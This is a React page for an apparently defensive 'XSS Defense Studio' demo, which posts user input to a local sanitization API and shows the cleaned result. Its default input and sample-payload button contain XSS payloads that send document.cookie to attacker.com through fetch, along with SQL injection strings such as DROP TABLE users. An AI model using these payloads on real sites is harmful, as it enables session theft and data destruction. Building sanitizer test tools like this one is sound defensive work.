"use client";

import React, { useState } from "react";
import { ShieldAlert, ShieldCheck, Bug, Code2, Terminal, Loader2 } from "lucide-react";

export default function XssDefenseStudioPage() {
  const [rawInput, setRawInput] = useState<string>(
    "<sc" +
      "ript>alert('XSS Steal Token: ' + document.cookie)</sc" +
      "ript><img src=x onerror=\"fetch('https://attacker.com/steal?c='+document.cookie)\">; DROP TABLE users;--"
  );
  const [result, setResult] = useState<any>(null);
  const [loading, setLoading] = useState<boolean>(false);

  const handleTestSanitization = async () => {
    setLoading(true);
    try {
      const res = await fetch("http://localhost:4001/api/security/xss-sanitize", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ rawInput }),
      });

      const json = await res.json();
      if (json.success && json.data) {
        setResult(json.data);
      }
    } catch (err: any) {
      alert(`Sanitization Error: ${err.message}`);
    } finally {
      setLoading(false);
    }
  };

  const loadSamplePayload = () => {
    setRawInput(
      "<sc" +
        "ript>fetch('https://attacker.com/cookie?c='+document.cookie)</sc" +
        "ript><b onmouseover=\"alert('xss')\">Hover Sale Hoodies</b>-- UNION SELECT * FROM users;"
    );
  };

  return (
    <div className="min-h-screen bg-[#0b1120] text-slate-100 font-sans p-6 lg:p-10 space-y-8">
      <div className="max-w-7xl mx-auto space-y-8">
        {/* Header */}
        <div className="flex flex-col sm:flex-row sm:items-center justify-between border-b border-slate-700/60 pb-5 gap-4">
          <div>
            <div className="flex items-center space-x-2 text-indigo-400 text-xs font-bold uppercase tracking-wider mb-1">
              <Bug className="h-4 w-4" />
              <span>XSS, SQLi & Content Security Policy (CSP) Studio</span>
            </div>
            <h1 className="text-2xl font-bold uppercase tracking-tight text-white">
              Injection & XSS Attack Defense
            </h1>
          </div>

          <div className="flex items-center space-x-2 bg-emerald-500/10 border border-emerald-500/30 text-emerald-400 px-3 py-1.5 rounded-xl text-xs font-mono font-bold">
            <ShieldCheck className="h-4 w-4" />
            <span>DOMPurify & Helmet CSP Active</span>
          </div>
        </div>

        {/* Interactive Studio Grid */}
        <div className="grid grid-cols-1 lg:grid-cols-2 gap-8">
          {/* Left Column: Raw Payload Test Input */}
          <div className="bg-[#1e293b] border border-slate-700/60 rounded-3xl p-6 lg:p-8 space-y-6 shadow-xl">
            <div className="flex justify-between items-center border-b border-slate-700/60 pb-3">
              <span className="text-xs font-bold uppercase tracking-widest text-slate-300 flex items-center gap-2">
                <Terminal className="h-4 w-4 text-indigo-400" />
                <span>Malicious Payload Input Test</span>
              </span>

              <button
                onClick={loadSamplePayload}
                className="text-[11px] font-mono text-indigo-400 hover:underline"
              >
                Load Sample Payload
              </button>
            </div>

            <div className="space-y-2">
              <label className="text-[11px] font-mono text-slate-400 block uppercase">
                Raw Request Body / Search Query
              </label>
              <textarea
                rows={6}
                value={rawInput}
                onChange={(e) => setRawInput(e.target.value)}
                className="w-full bg-[#0f172a] border border-slate-700 rounded-2xl p-4 text-white font-mono text-xs outline-none focus:border-indigo-500"
              />
            </div>

            <button
              onClick={handleTestSanitization}
              disabled={loading}
              className="w-full bg-indigo-600 hover:bg-indigo-500 text-white py-3.5 rounded-xl font-bold uppercase text-xs tracking-wider flex items-center justify-center space-x-2 transition-all shadow-md"
            >
              {loading ? (
                <Loader2 className="h-4 w-4 animate-spin" />
              ) : (
                <>
                  <ShieldAlert className="h-4 w-4" />
                  <span>Execute DOMPurify & Injection Defense Pass</span>
                </>
              )}
            </button>
          </div>

          {/* Right Column: Sanitized Output Inspection */}
          <div className="bg-[#1e293b] border border-slate-700/60 rounded-3xl p-6 lg:p-8 space-y-6 shadow-xl">
            <div className="flex justify-between items-center border-b border-slate-700/60 pb-3">
              <span className="text-xs font-bold uppercase tracking-widest text-slate-300 flex items-center gap-2">
                <Code2 className="h-4 w-4 text-emerald-400" />
                <span>Cleaned Safe Output</span>
              </span>

              {result && (
                <span
                  className={`px-3 py-1 rounded-full text-[10px] font-mono font-bold border ${
                    result.hasXssThreat
                      ? "bg-amber-500/10 border-amber-500/30 text-amber-400"
                      : "bg-emerald-500/10 border-emerald-500/30 text-emerald-400"
                  }`}
                >
                  {result.hasXssThreat ? "XSS / SQLi Threat Neutralized" : "Safe Payload"}
                </span>
              )}
            </div>

            {result ? (
              <div className="space-y-4 font-mono text-xs">
                <div className="p-4 bg-[#0f172a] border border-slate-800 rounded-2xl space-y-2">
                  <span className="text-[10px] text-slate-500 block uppercase">
                    Sanitized Output String
                  </span>
                  <div className="text-emerald-400 font-bold break-all">
                    {result.sanitizedOutput || "(Entire payload stripped - 0 HTML tags allowed)"}
                  </div>
                </div>

                <div className="p-4 bg-[#0f172a] border border-slate-800 rounded-2xl space-y-2 text-[11px] text-slate-300">
                  <div className="text-[10px] text-indigo-400 font-bold uppercase">
                    Active Security Enforcements
                  </div>
                  <ul className="space-y-1 list-disc pl-4 text-slate-400">
                    <li>
                      DOMPurify: Stripped script tags and event handlers (`onerror`, `onload`).
                    </li>
                    <li>Injection Filter: Neutralized SQL comment sequences (`--`, `;`).</li>
                    <li>MongoDB Sanitizer: Blocked operator keys (`$where`, `$gt`, `$ne`).</li>
                    <li>Helmet CSP: Strict Content-Security-Policy headers applied.</li>
                  </ul>
                </div>
              </div>
            ) : (
              <div className="py-20 text-center text-slate-500 font-mono text-xs">
                Enter payload and click execute to verify real-time XSS sanitization.
              </div>
            )}
          </div>
        </div>
      </div>
    </div>
  );
}
